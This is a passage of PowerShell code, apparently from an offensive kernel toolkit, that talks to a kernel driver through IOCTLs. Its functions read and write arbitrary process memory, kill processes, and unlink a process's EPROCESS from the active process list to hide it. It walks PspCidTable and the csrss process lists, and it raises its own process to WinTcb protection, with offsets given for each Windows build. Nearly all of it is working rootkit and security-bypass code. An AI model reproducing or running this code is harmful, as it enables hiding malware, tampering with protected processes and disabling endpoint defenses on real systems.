            EBX           = [Int32][Marshal]::ReadInt32($inOutPtr, 12)
            ECX           = [Int32][Marshal]::ReadInt32($inOutPtr, 16)
            EDX           = [Int32][Marshal]::ReadInt32($inOutPtr, 20)
            Status        = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}
#endregion
#region Process
# IOCTL_READ_PROCESS_MEM (0x806 -> 0x222018)  | Size: 40 bytes
# IOCTL_WRITE_PROCESS_MEM (0x814 -> 0x222050) | Size: 40 bytes
function Read-ProcessMemory {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId,
        [Parameter(Mandatory)][Int64]$TargetAddress,
        [Int64]$Size = 64,
        [switch]$HexView
    )
    Assert-KernelHandle $Handle

    $localRecvBuf = Set-IntPtr -Size $Size
    $inOutPtr     = Set-IntPtr -Size 40 -TypeSize ([Int32], [Int32], [Int64], [Int64], [Int64], [Int64]) -Values (
        $ProcessId,
        0,
        $TargetAddress,
        [Int64]$localRecvBuf.ToInt64(),
        $Size,
        0
    )
    try {
        $status    = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222018 -InOutPtr $inOutPtr -InputSize 40 -OutputSize 40
        $bytesRead = [Int64][Marshal]::ReadInt64($inOutPtr, 32)
        $copied    = @()

        if ($bytesRead -gt 0) {
            $len = [Int32][Math]::Min($bytesRead, $Size)
            $copied = New-Object Byte[] $len
            [Marshal]::Copy($localRecvBuf, $copied, 0, $len)
            if ($HexView) {
                Format-HexView -Address $localRecvBuf -Size $len -Mode 16x
            }
        }

        [PSCustomObject]@{
            ProcessId     = $ProcessId
            TargetAddress = $TargetAddress
            BytesRead     = $bytesRead
            Bytes         = $copied
            Status        = $status
        }
    }
    finally {
        Release-IntPtr $localRecvBuf -Method Auto
        Release-IntPtr $inOutPtr -Method Auto
    }
}
function Write-ProcessMemory {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId,
        [Parameter(Mandatory)][Int64]$TargetAddress,
        [Parameter(Mandatory)][Byte[]]$Bytes
    )
    Assert-KernelHandle $Handle
    if ($Bytes.Length -eq 0) { throw "Bytes array cannot be empty." }

    $srcBuf   = Set-IntPtr -Size $Bytes.Length
    $inOutPtr = Set-IntPtr -Size 40 -TypeSize ([Int32], [Int32], [Int64], [Int64], [Int64], [Int64]) -Values (
        $ProcessId,
        0,
        $TargetAddress,
        [Int64]$srcBuf.ToInt64(),
        [Int64]$Bytes.Length,
        0
    )
    try {
        [Marshal]::Copy($Bytes, 0, $srcBuf, $Bytes.Length)
        $status       = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222050 -InOutPtr $inOutPtr -InputSize 40 -OutputSize 40
        $bytesWritten = [Int64][Marshal]::ReadInt64($inOutPtr, 32)

        [PSCustomObject]@{
            ProcessId    = $ProcessId
            TargetAddress = $TargetAddress
            BytesWritten = $bytesWritten
            Status       = $status
        }
    }
    finally {
        Release-IntPtr $srcBuf -Method Auto
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_TERMINATE_PROCESS (0x805 -> 0x222014) | Size: 8 bytes
function Stop-TargetProcess {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId,
        [Int32]$ExitStatus = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 8 -TypeSize ([Int32], [Int32]) -Values ($ProcessId, $ExitStatus)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222014 -InOutPtr $inOutPtr -InputSize 8 -OutputSize 0
        [PSCustomObject]@{
            ProcessId  = $ProcessId
            ExitStatus = $ExitStatus
            Status     = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_GET_EPROCESS (0x80E -> 0x222038) | Size: 16 bytes
function Get-ProcessEprocess {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 16 -TypeSize ([Int32], [Int32], [Int64]) -Values ($ProcessId, 0, 0)
    try {
        $status   = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222038 -InOutPtr $inOutPtr -InputSize 16 -OutputSize 16
        $eprocess = [Int64][Marshal]::ReadInt64($inOutPtr, 8)

        [PSCustomObject]@{
            ProcessId       = $ProcessId
            EprocessAddress = $eprocess
            Status          = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_UNLINK_EPROCESS (0x81C -> 0x222070) | Size: 24 bytes
function Unhook-ProcessTarget {
    [CmdletBinding(DefaultParameterSetName = 'ByEprocess')]
    param(
        [Parameter(Mandatory)]
        [IntPtr]$Handle,

        [Parameter(Mandatory, ParameterSetName = 'ByEprocess')]
        [Int64]$EprocessAddress,

        [Parameter(Mandatory, ParameterSetName = 'ByPid')]
        [UInt32]$TargetPid,

        [Parameter(Mandatory, ParameterSetName = 'ByHandle')]
        [IntPtr]$ProcessHandle,

        [Int64]$ActiveProcessLinksOffset = 0
    )

    Assert-KernelHandle $Handle

    if ($ActiveProcessLinksOffset -le 0) {
        $build = [int](Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion').CurrentBuildNumber
        $ActiveProcessLinksOffset = switch ($build) {
            { $_ -ge 26100 }                  { 0x1D8 }
            { $_ -ge 18363 -and $_ -le 22631 } { 0x448 }
            { $_ -in 18362 }                   { 0x2F0 }
            { $_ -ge 15063 -and $_ -le 17763 } { 0x2E8 }
            { $_ -ge 10240 -and $_ -le 14393 } { 0x2F0 }
            default                            { 0x448 }
        }
    }

    [UInt32]$mode = 0
    [UInt32]$pidVal = 0
    [Int64]$eprocVal = 0
    [Int64]$procHandleVal = 0

    switch ($PSCmdlet.ParameterSetName) {
        'ByEprocess' {
            if ($EprocessAddress -eq 0) { throw "EprocessAddress cannot be 0." }
            $mode = 0
            $eprocVal = $EprocessAddress
        }
        'ByPid' {
            if ($TargetPid -eq 0) { throw "TargetPid cannot be 0." }
            $mode = 1
            $pidVal = $TargetPid
        }
        'ByHandle' {
            if ($ProcessHandle -eq [IntPtr]::Zero) { throw "ProcessHandle cannot be Zero." }
            $mode = 2
            $procHandleVal = $ProcessHandle.ToInt64()
        }
    }

    $structSize = 40
    $inOutPtr   = Set-IntPtr -Size $structSize -TypeSize ([UInt32], [UInt32], [Int64], [Int64], [Int64], [Int32], [UInt32]) -Values (
        $mode,
        $pidVal,
        $eprocVal,
        $procHandleVal,
        $ActiveProcessLinksOffset,
        [Int32]0,
        [UInt32]0
    )

    try {
        $status         = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222070 -InOutPtr $inOutPtr -InputSize $structSize -OutputSize $structSize
        $internalStatus = [Int32][Marshal]::ReadInt32($inOutPtr, 32)

        [PSCustomObject]@{
            Mode                     = $PSCmdlet.ParameterSetName
            InternalStatus           = '0x{0:X8}' -f ([UInt32]$internalStatus)
            Status                   = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# eProc
function Get-ProcessList {
    param (
        [Parameter(Mandatory)]
        [IntPtr]$Handle,

        [Parameter(Mandatory)]
        [ValidateSet('CidTable','ActiveLinks','CsrList')]
        [string]$Source,

        [switch]$Format
    )

    # -- Resolve EPROCESS offsets by build ----------------------
    $build = [int](Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion').CurrentBuildNumber

    # _EPROCESS offsets shift at Win11 24H2 (build 26100+)
    if ($build -ge 26100) {
        $EP_PID   = 0x1D0
        $EP_LINKS = 0x1D8     # ActiveProcessLinks (LIST_ENTRY: Flink, Blink)
        $EP_NAME  = 0x338
    } else {
        $EP_PID   = 0x440
        $EP_LINKS = 0x448     # ActiveProcessLinks
        $EP_NAME  = 0x5A8
    }

    # _HANDLE_TABLE.TableCode = 0x08 - frozen across all modern builds
    $HT_TABLECODE = 0x08

    # Read one block per object: from PID field through end of Name field
    $EP_READ_BASE = $EP_PID
    $EP_READ_SIZE = ($EP_NAME + 15) - $EP_PID
    $ProcID_OFF   = 0
    $NAME_OFF     = $EP_NAME  - $EP_PID
    $FLINK_OFF    = $EP_LINKS - $EP_PID

    # PEB offset (needed for CsrList; harmless to resolve for all)
    if ($build -ge 26100) {
        $EP_PEB = 0x2E0
    } else {
        $EP_PEB = 0x550
    }

    $nt = Get-KernelModuleInfo -Handle $Handle -ModuleName 'ntoskrnl.exe'

    # ---------------------------------------------------------------
    #  CidTable - walk PspCidTable handle table (processes + threads)
    # ---------------------------------------------------------------

    if ($Source -eq 'CidTable') {

        # ExCreateHandleEx encoding:
        #   Encode:  entry = (ptr << 16) | 1
        #   Decode:  ptr   = (entry >> 16) & ~0xF, then sign-extend


        # -- Resolve PspCidTable -------------------------------
        $cidPtr    = $nt.ImageBase + (Resolve-SymbolRva -FunctionName 'PspCidTable')
        $htVA      = Invoke-VARead -Handle $Handle -VA $cidPtr -AsLong
        $htBytes   = Invoke-VARead -Handle $Handle -VA $htVA -BlockSize 0x80
        $tableCode = [BitConverter]::ToInt64($htBytes, $HT_TABLECODE)
        $level     = [int]($tableCode -band 3)
        $tableBase = $tableCode -band [Int64](-4)

        # -- Decoder: bits 20-63 - pointer, sign-extend -------
        $Decode = {
            param($v)
            $p = ($v -shr 16) -band [Int64]0xFFFFFFFFFFF0
            if ($p -band [Int64]0x800000000000) { $p = $p -bor [Int64]0xFFFF000000000000 }
            $p
        }

        # -- Collect leaf pages --------------------------------
        $leaves = [System.Collections.Generic.List[Int64]]::new()
        if ($level -eq 0) {
            $leaves.Add($tableBase)
        } elseif ($level -eq 1) {
            $ptrs = Invoke-VARead -Handle $Handle -VA $tableBase -BlockSize 4096
            for ($i = 0; $i -lt 512; $i++) {
                $p = [BitConverter]::ToInt64($ptrs, $i * 8)
                if ($p -ne 0 -and $p -lt 0) { $leaves.Add($p) }
            }
        } elseif ($level -eq 2) {
            $l2 = Invoke-VARead -Handle $Handle -VA $tableBase -BlockSize 4096
            for ($i = 0; $i -lt 512; $i++) {
                $l1p = [BitConverter]::ToInt64($l2, $i * 8)
                if ($l1p -eq 0 -or $l1p -gt 0) { continue }
                $l1 = Invoke-VARead -Handle $Handle -VA $l1p -BlockSize 4096
                for ($j = 0; $j -lt 512; $j++) {
                    $p = [BitConverter]::ToInt64($l1, $j * 8)
                    if ($p -ne 0 -and $p -lt 0) { $leaves.Add($p) }
                }
            }
        }

        # -- Walk entries --------------------------------------
        $procs = [System.Collections.Generic.List[PSObject]]::new()
        $thrds = [System.Collections.Generic.List[PSObject]]::new()

        for ($pg = 0; $pg -lt $leaves.Count; $pg++) {
            $page = Invoke-VARead -Handle $Handle -VA $leaves[$pg] -BlockSize 4096
            if (-not $page) { continue }

            for ($e = 0; $e -lt 256; $e++) {
                $raw = [BitConverter]::ToInt64($page, $e * 16)
                if ($raw -eq 0) { continue }

                $obj = & $Decode $raw
                if ($obj -eq 0 -or $obj -gt 0) { continue }

                $cid = ($pg * 256 + $e) * 4

                $chunk = Invoke-VARead -Handle $Handle -VA ($obj + $EP_READ_BASE) -BlockSize $EP_READ_SIZE
                if (-not $chunk) { continue }

                $ProcID = [BitConverter]::ToInt64($chunk, $ProcID_OFF)

                if ($ProcID -eq $cid) {
                    $nm = [Text.Encoding]::ASCII.GetString($chunk, $NAME_OFF, 15).Trim("`0")
                    $procs.Add([pscustomobject]@{ PID=$cid; Addr=$obj; Name=$nm })
                } else {
                    $thrds.Add([pscustomobject]@{ TID=$cid; Addr=$obj })
                }
            }
        }

        if ($Format.IsPresent) {
            $procs | Format-Table @{n='PID';e={$_.PID};w=8},
                                  @{n='EPROCESS';e={'0x'+$_.Addr.ToString('X16')};w=20},
                                  @{n='Name';e={$_.Name}} -AutoSize
            return
        }
        return [pscustomobject]@{
            Source     = 'CidTable'
            Processes  = $procs
            Threads    = $thrds
            TableLevel = $level
            LeafPages  = $leaves.Count
            Build      = $build
        }
    }

    # --------------------------------------------------------------
    #  ActiveLinks - walk PsActiveProcessHead doubly-linked list
    # --------------------------------------------------------------

    if ($Source -eq 'ActiveLinks') {

        # -- Resolve PsActiveProcessHead -----------------------
        $head  = $nt.ImageBase + (Resolve-SymbolRva -FunctionName 'PsActiveProcessHead')
        $flink = Invoke-VARead -Handle $Handle -VA $head -AsLong

        # -- Walk the circular list ----------------------------
        $procs   = [System.Collections.Generic.List[PSObject]]::new()
        $current = $flink
        $safety  = 0

        while ($current -ne $head -and $current -ne 0 -and $safety -lt 10000) {
            $safety++

            $eproc = $current - $EP_LINKS

            $chunk = Invoke-VARead -Handle $Handle -VA ($eproc + $EP_READ_BASE) -BlockSize $EP_READ_SIZE
            if (-not $chunk) {
                Write-Host "  [!] Failed read at EPROCESS 0x$($eproc.ToString('X16'))" -Fore Red
                break
            }

            $ProcID = [BitConverter]::ToInt64($chunk, $ProcID_OFF)
            $name   = [Text.Encoding]::ASCII.GetString($chunk, $NAME_OFF, 15).Trim("`0")
            $next   = [BitConverter]::ToInt64($chunk, $FLINK_OFF)

            $procs.Add([pscustomobject]@{
                PID      = [int]$ProcID
                EPROCESS = $eproc
                Name     = $name
            })

            $current = $next
        }

        # -- Output --------------------------------------------
        if ($safety -ge 10000) {
            Write-Host "`n  [!] Safety limit hit - possible corrupted list" -Fore Red
        }

        if ($Format.IsPresent) {
            $procs | Format-Table @{n='PID';e={$_.PID};w=8},
                                  @{n='EPROCESS';e={'0x'+$_.EPROCESS.ToString('X16')};w=20},
                                  @{n='Name';e={$_.Name}} -AutoSize
            return
        }
        return [pscustomobject]@{
            Source    = 'ActiveLinks'
            Processes = $procs
            Count     = $procs.Count
            Head      = $head
            Build     = $build
        }
    }

    # ---------------------------------------------------------------
    #  CsrList - walk csrss.exe's internal CSR_PROCESS linked list
    #  Requires: Set-ProcessProtection to elevate caller to PP WinTcb
    # ---------------------------------------------------------------

    if ($Source -eq 'CsrList') {

        # -- Find Session-0 csrss (the main one) --------------
        $csrssPid = [System.Diagnostics.Process]::GetProcessesByName('csrss').Id |
                    Sort-Object | Select-Object -First 1

        # -- Elevate to PP WinTcb so we can read csrss --------
        $myPid = $PID
        Set-ProcessProtection -Handle $Handle -ProcessId $myPid -Signer WinTcb -Type PP -NoLog | Out-Null

        # Helper: read bytes from csrss user-mode VA
        $CsrRead = {
            param([Int64]$addr, [int]$size)
            (Read-ProcessMemory -Handle $Handle -ProcessId $csrssPid -TargetAddress $addr -Size $size).Bytes
        }
        $CsrReadLong = {
            param([Int64]$addr)
            $b = & $CsrRead $addr 8
            [BitConverter]::ToInt64($b, 0)
        }

        # -- Find csrsrv.dll base via .NET Process.Modules ----
        $csrsrv = [System.Diagnostics.Process]::GetProcessById($csrssPid).Modules |
                  Where-Object { $_.ModuleName -ieq 'csrsrv.dll' }

        if (-not $csrsrv) {
            Write-Host "  [!] csrsrv.dll not found in csrss module list" -Fore Red
            Set-ProcessProtection -Handle $Handle -ProcessId $myPid -Signer None -Type None -NoLog | Out-Null
            return
        }
        $csrsrvBase = $csrsrv.BaseAddress.ToInt64()

        # -- CsrRootProcess: global pointer at csrsrv+0x12608 -
        $RVA         = Resolve-SymbolRva -BinaryPath 'C:\windows\system32\csrsrv.dll' -FunctionName CsrRootProcess
        $csrRootPtr  = $csrsrvBase + $RVA
        $csrRootAddr = & $CsrReadLong $csrRootPtr

        # -- Walk CSR_PROCESS.ListLink circular list ----------
        # CSR_PROCESS (x64, stable since Win7):
        #   +0x00  CLIENT_ID  ClientId   (.UniqueProcess = PID, .UniqueThread = TID)
        #   +0x10  LIST_ENTRY ListLink   (Flink, Blink)
        #   +0x20  LIST_ENTRY ThreadList
        $CSR_CLIENTID = 0x00
        $CSR_LISTLINK = 0x10

        $rootListLink = $csrRootAddr + $CSR_LISTLINK   # list head
        $flink        = & $CsrReadLong $rootListLink   # first entry's ListLink

        $procs   = [System.Collections.Generic.List[PSObject]]::new()

        # Add root process itself
        $rootPid = [int](& $CsrReadLong ($csrRootAddr + $CSR_CLIENTID))
        $procs.Add([pscustomobject]@{
            PID       = $rootPid
            CSR_PROCESS = $csrRootAddr
            Name      = 'csrss'
        })

        $current = $flink
        $safety  = 0

        while ($current -ne $rootListLink -and $current -ne 0 -and $safety -lt 10000) {
            $safety++

            # current points to ListLink field; back up to CSR_PROCESS base
            $csrProc = $current - $CSR_LISTLINK
            $ProcID  = [int](& $CsrReadLong ($csrProc + $CSR_CLIENTID))

            # Resolve process name from EPROCESS via kernel read
            $name = ''
            try {
                $ep = (Get-ProcessEprocess -Handle $Handle -ProcessId $ProcID).EprocessAddress
                if ($ep -ne 0) {
                    $nameBytes = Invoke-VARead -Handle $Handle -VA ($ep + $EP_NAME) -BlockSize 15
                    $name = [Text.Encoding]::ASCII.GetString($nameBytes).Trim("`0")
                }
            } catch { }

            $procs.Add([pscustomobject]@{
                PID         = $ProcID
                CSR_PROCESS = $csrProc
                Name        = $name
            })

            $current = & $CsrReadLong $current   # ListLink.Flink
        }

        # -- Restore protection & output -----------------------
        Set-ProcessProtection -Handle $Handle -ProcessId $myPid -Signer None -Type None -NoLog | Out-Null

        if ($safety -ge 10000) {
            Write-Warning "`n  [!] Safety limit hit - possible corrupted list" -Fore Red
        }

        if ($Format.IsPresent) {
            $procs | Format-Table @{n='PID';e={$_.PID};w=8},
                                  @{n='CSR_PROCESS';e={'0x'+$_.CSR_PROCESS.ToString('X16')};w=20},
                                  @{n='Name';e={$_.Name}} -AutoSize
            return
        }
        return [pscustomobject]@{
            Source      = 'CsrList'
            Processes   = $procs
            Count       = $procs.Count
            CsrssPid    = $csrssPid
            CsrsrvBase  = $csrsrvBase
            Build       = $build
        }
    }
}
function Get-EprocessInfo {
    <#
    .SYNOPSIS
        Reads an EPROCESS blob via kernel driver and parses interesting fields.
    .PARAMETER Handle
        Driver handle from Get-DriverHandle.
    .PARAMETER ProcessId
        Target PID. Uses Get-ProcessEprocess to resolve EPROCESS VA.
    .PARAMETER EprocessAddress
        Direct EPROCESS VA (skip PID lookup).
    #>
    [CmdletBinding(DefaultParameterSetName = 'ByPid')]
    param(
        [Parameter(Mandatory)]
        [IntPtr]$Handle,

        [Parameter(Mandatory, ParameterSetName = 'ByPid')]
        [Int32]$ProcessId,

        [Parameter(Mandatory, ParameterSetName = 'ByAddress')]
        [Int64]$EprocessAddress
    )

    # -- Resolve EPROCESS VA --------------------------------------
    if ($PSCmdlet.ParameterSetName -eq 'ByPid') {
        $EprocessAddress = (Get-ProcessEprocess -Handle $Handle -ProcessId $ProcessId).EprocessAddress
        if (-not $EprocessAddress) {
            Write-Error "Failed to get EPROCESS for PID $ProcessId"
            return
        }
    }

    # -- Build-dependent offset table -----------------------------
    $build = [System.Environment]::OSVersion.Version.Build

    if ($build -ge 26100) {
        # Win11 24H2+ (sizeof 0x840)
        $sz = 0x840
        $off = @{
            UniqueProcessId           = 0x1D0   # VOID*
            ActiveProcessLinks        = 0x1D8   # LIST_ENTRY
            Flags2                    = 0x1F0   # ULONG
            Flags                     = 0x1F4   # ULONG
            CreateTime                = 0x1F8   # LARGE_INTEGER
            PeakVirtualSize           = 0x220   # ULONGLONG
            VirtualSize               = 0x228   # ULONGLONG
            SessionProcessLinks       = 0x230   # LIST_ENTRY
            Token                     = 0x248   # EX_FAST_REF
            InheritedFromUniqueProcessId = 0x2D0 # VOID*
            Peb                       = 0x2E0   # PEB*
            ObjectTable               = 0x300   # HANDLE_TABLE*
            DebugPort                 = 0x308   # VOID*
            WoW64Process              = 0x310   # EWOW64PROCESS*
            ImageFileName             = 0x338   # UCHAR[15]
            PriorityClass             = 0x347   # UCHAR
            ThreadListHead            = 0x370   # LIST_ENTRY
            ActiveThreads             = 0x380   # ULONG
            ImagePathHash             = 0x384   # ULONG
            DefaultHardErrorProcessing = 0x388  # ULONG
            LastThreadExitStatus      = 0x38C   # LONG
            MmProcessLinks            = 0x540   # LIST_ENTRY
            ExitStatus                = 0x554   # LONG
            ExitTime                  = 0x5C0   # LARGE_INTEGER
            SignatureLevel            = 0x5F8   # UCHAR
            SectionSignatureLevel     = 0x5F9   # UCHAR
            Protection                = 0x5FA   # PS_PROTECTION (1 byte)
            Flags3                    = 0x5FC   # ULONG
            Win32Process              = 0x298   # VOID*
            Job                       = 0x2A0   # EJOB*
            SectionBaseAddress        = 0x2B0   # VOID*
            Cookie                    = 0x2B8   # ULONG
        }

    } else {

        # Win10 all / Win11 21H2-23H2 / Server 2022 (sizeof 0xB80)
        $sz = 0xB80
        $off = @{
            UniqueProcessId           = 0x440
            ActiveProcessLinks        = 0x448
            Flags2                    = 0x460
            Flags                     = 0x464
            CreateTime                = 0x468
            PeakVirtualSize           = 0x490
            VirtualSize               = 0x498
            SessionProcessLinks       = 0x4A0
            Token                     = 0x4B8
            InheritedFromUniqueProcessId = 0x540
            Peb                       = 0x550
            ObjectTable               = 0x570
            DebugPort                 = 0x578
            WoW64Process              = 0x580
            ImageFileName             = 0x5A8
            PriorityClass             = 0x5B7
            ThreadListHead            = 0x5E0
            ActiveThreads             = 0x5F0
            ImagePathHash             = 0x5F4
            DefaultHardErrorProcessing = 0x5F8
            LastThreadExitStatus      = 0x5FC
            MmProcessLinks            = 0x7C0
            ExitStatus                = 0x7D4
            ExitTime                  = 0x840
            SignatureLevel            = 0x878
            SectionSignatureLevel     = 0x879
            Protection                = 0x87A
            Flags3                    = 0x87C
            Win32Process              = 0x508
            Job                       = 0x510
            SectionBaseAddress        = 0x520
            Cookie                    = 0x528
        }
    }

    # -- Read the full EPROCESS blob ------------------------------
    $result = Invoke-VARead -Handle $Handle -VA $EprocessAddress -BlockSize $sz
    if (-not $result) {
        Write-Error "Failed to read EPROCESS at 0x$($EprocessAddress.ToString('X'))"
        return
    }

    $buf = $result
    $r = [System.IO.BinaryReader]::new([System.IO.MemoryStream]::new($buf))

    # -- Helper: read value at offset -----------------------------
    function ReadAt([int]$offset, [string]$type) {
        $r.BaseStream.Position = $offset
        switch ($type) {
            'Int64'   { $r.ReadInt64()  }
            'Int32'   { $r.ReadInt32() }
            'Int16'   { $r.ReadInt16() }
            'Byte'    { $r.ReadByte()  }
        }
    }

    # -- Parse fields ---------------------------------------------
    $pid_         = ReadAt $off.UniqueProcessId       'Int64'
    $ppid         = ReadAt $off.InheritedFromUniqueProcessId 'Int64'
    $createTicks  = ReadAt $off.CreateTime             'Int64'
    $exitTicks    = ReadAt $off.ExitTime               'Int64'
    $exitStatus   = ReadAt $off.ExitStatus             'Int32'
    $lastThreadExit = ReadAt $off.LastThreadExitStatus 'Int32'
    $activeThreads = ReadAt $off.ActiveThreads         'Int32'
    $flags        = ReadAt $off.Flags                  'Int32'
    $flags2       = ReadAt $off.Flags2                 'Int32'
    $flags3       = ReadAt $off.Flags3                 'Int32'
    $peakVS       = ReadAt $off.PeakVirtualSize        'Int64'
    $virtualSize  = ReadAt $off.VirtualSize            'Int64'
    $peb          = ReadAt $off.Peb                    'Int64'
    $token        = ReadAt $off.Token                  'Int64'
    $objectTable  = ReadAt $off.ObjectTable            'Int64'
    $debugPort    = ReadAt $off.DebugPort              'Int64'
    $wow64        = ReadAt $off.WoW64Process           'Int64'
    $win32proc    = ReadAt $off.Win32Process           'Int64'
    $job          = ReadAt $off.Job                    'Int64'
    $sectionBase  = ReadAt $off.SectionBaseAddress     'Int64'
    $cookie       = ReadAt $off.Cookie                 'Int32'
    $sigLevel     = ReadAt $off.SignatureLevel          'Byte'
    $secSigLevel  = ReadAt $off.SectionSignatureLevel   'Byte'
    $protByte     = ReadAt $off.Protection              'Byte'
    $priorityClass = ReadAt $off.PriorityClass          'Byte'
    $imagePathHash = ReadAt $off.ImagePathHash          'Int32'
    $hardError    = ReadAt $off.DefaultHardErrorProcessing 'Int32'

    # ImageFileName - 15-byte ASCII string
    $r.BaseStream.Position = $off.ImageFileName
    $nameBytes = $r.ReadBytes(15)
    $nameLen   = [Array]::IndexOf($nameBytes, [byte]0)
    if ($nameLen -lt 0) { $nameLen = 15 }
    $imageName = [System.Text.Encoding]::ASCII.GetString($nameBytes, 0, $nameLen)

    # ActiveProcessLinks (Flink/Blink)
    $aplFlink = ReadAt $off.ActiveProcessLinks       'Int64'
    $aplBlink = ReadAt ($off.ActiveProcessLinks + 8) 'Int64'

    # Token - strip EX_FAST_REF low 4 bits
    $tokenClean = $token -band 0xFFFFFFFFFFFFFFF0

    # CreateTime / ExitTime - convert from NT file time
    $createDT = if ($createTicks -gt 0) { [DateTime]::FromFileTimeUtc($createTicks) } else { $null }
    $exitDT   = if ($exitTicks   -gt 0) { [DateTime]::FromFileTimeUtc($exitTicks)   } else { $null }

    # Protection decode
    $protType   = ($protByte -shr 0) -band 0x7   # bits 0-2
    $protAudit  = ($protByte -shr 3) -band 0x1   # bit 3
    $protSigner = ($protByte -shr 4) -band 0xF   # bits 4-7

    $signerNames = @{
        0 = 'None'; 1 = 'Authenticode'; 2 = 'CodeGen'; 3 = 'Antimalware'
        4 = 'Lsa'; 5 = 'Windows'; 6 = 'WinTcb'; 7 = 'WinSystem'; 8 = 'App'
    }
    $typeNames = @{ 0 = 'None'; 1 = 'ProtectedLight'; 2 = 'Protected' }

    $protDesc = "$($typeNames[[int]$protType])-$($signerNames[[int]$protSigner])"
    if ($protByte -eq 0) { $protDesc = 'None' }

    # Flags decode - interesting bits
    $flagsDecode = [ordered]@{
        ProcessExiting   = [bool]($flags -band 0x4)
        ProcessDelete    = [bool]($flags -band 0x8)
        BreakOnTermination = [bool]($flags -band 0x2000)
        ProcessInSession = [bool]($flags -band 0x10000)
        HasAddressSpace  = [bool]($flags -band 0x40000)
        ProcessRundown   = [bool]($flags -band 0x4000000)
        ProcessInserted  = [bool]($flags -band 0x8000000)
        ProcessSelfDelete = [bool]($flags -band 0x40000000)
    }

    $flags3Decode = [ordered]@{
        SystemProcess     = [bool]($flags3 -band 0x1000)
        DisallowUserTerminate = [bool]($flags3 -band 0x10000000)
    }

    # ExitStatus decode
    $exitStatusHex = '0x' + ([Int32]$exitStatus).ToString('X8')
    $isAlive = ($exitStatus -eq 0x103)  # STATUS_PENDING = still alive

    $r.Close()

    # -- Output ---------------------------------------------------
    [PSCustomObject][ordered]@{
        EprocessAddress     = '0x{0:X}' -f $EprocessAddress
        PID                 = [Int32]$pid_
        PPID                = [Int32]$ppid
        ImageFileName       = $imageName
        IsAlive             = $isAlive
        ExitStatus          = $exitStatusHex
        LastThreadExitStatus = '0x{0:X8}' -f ([Int32]$lastThreadExit)
        ActiveThreads       = $activeThreads
        CreateTime          = $createDT
        ExitTime            = $exitDT
        Protection          = $protDesc
        ProtectionRaw       = '0x{0:X2}' -f $protByte
        SignatureLevel      = $sigLevel
        SectionSignatureLevel = $secSigLevel
        PriorityClass       = $priorityClass
        PEB                 = '0x{0:X}' -f $peb
        Token               = '0x{0:X}' -f $tokenClean
        ObjectTable         = '0x{0:X}' -f $objectTable
        DebugPort           = '0x{0:X}' -f $debugPort
        IsBeingDebugged     = ($debugPort -ne 0)
        IsWoW64             = ($wow64 -ne 0)
        WoW64Process        = '0x{0:X}' -f $wow64
        Win32Process        = '0x{0:X}' -f $win32proc
        IsGuiProcess        = ($win32proc -ne 0)
        Job                 = '0x{0:X}' -f $job
        InJob               = ($job -ne 0)
        SectionBaseAddress  = '0x{0:X}' -f $sectionBase
        Cookie              = '0x{0:X8}' -f $cookie
        VirtualSize         = '{0:N0} KB' -f ($virtualSize / 1KB)
        PeakVirtualSize     = '{0:N0} KB' -f ($peakVS / 1KB)
        ImagePathHash       = '0x{0:X8}' -f $imagePathHash
        HardErrorProcessing = $hardError
        Flags               = '0x{0:X8}' -f $flags
        FlagsDecode         = $flagsDecode
        Flags3              = '0x{0:X8}' -f $flags3
        Flags3Decode        = $flags3Decode
        APL_Flink           = '0x{0:X}' -f $aplFlink
        APL_Blink           = '0x{0:X}' -f $aplBlink
        Build               = $build
        EprocessSize        = '0x{0:X}' -f $sz
    }
}

# Protection
$script:PsProtectionOffset = 0
function Find-PsProtectionOffset {
    $build = [int](Get-CimInstance Win32_OperatingSystem).BuildNumber
    $script:PsProtectionOffset = switch ($true) {
        ($build -ge 26100) { 0x5FA; break }
        ($build -ge 19041) { 0x87A; break }
        ($build -ge 18362) { 0x6FA; break }
        ($build -ge 17134) { 0x6CA; break }
        ($build -ge 14393) { 0x6C2; break }
        ($build -ge 10240) { 0x6AA; break }
        default            { 0x87A }
    }
}
function Get-ProcessProtection {
    param(
        [Parameter(Mandatory)]
        [IntPtr]$Handle,
        [Parameter(Mandatory)]
        [Int32]$ProcessId
    )
    Assert-KernelHandle $Handle

    if ($script:PsProtectionOffset -eq 0) { Find-PsProtectionOffset }

    $eproc = Get-ProcessEprocess -Handle $Handle -ProcessId $ProcessId
    if (-not $eproc.Status.Success) { throw "Failed to get EPROCESS for PID $ProcessId : 0x$($eproc.Status.NTSTATUS)" }

    $protAddr = [Int64]$eproc.EprocessAddress + $script:PsProtectionOffset

    $readResult = Read-KernelVaToUserAlloc -Handle $Handle -TargetVA $protAddr -Size 1
    if (-not $readResult.Status.Success) { throw "Failed to read PS_PROTECTION: 0x$($readResult.Status.NTSTATUS)" }

    $protByte = 0
    try { $protByte = [Marshal]::ReadByte([IntPtr]$readResult.AllocatedUserPtr) }
    finally { Release-IntPtr ([IntPtr]$readResult.AllocatedUserPtr) -Method NtHandle }

    $signerInt = ($protByte -shr 4) -band 0x0F
    $typeInt   = $protByte -band 0x0F

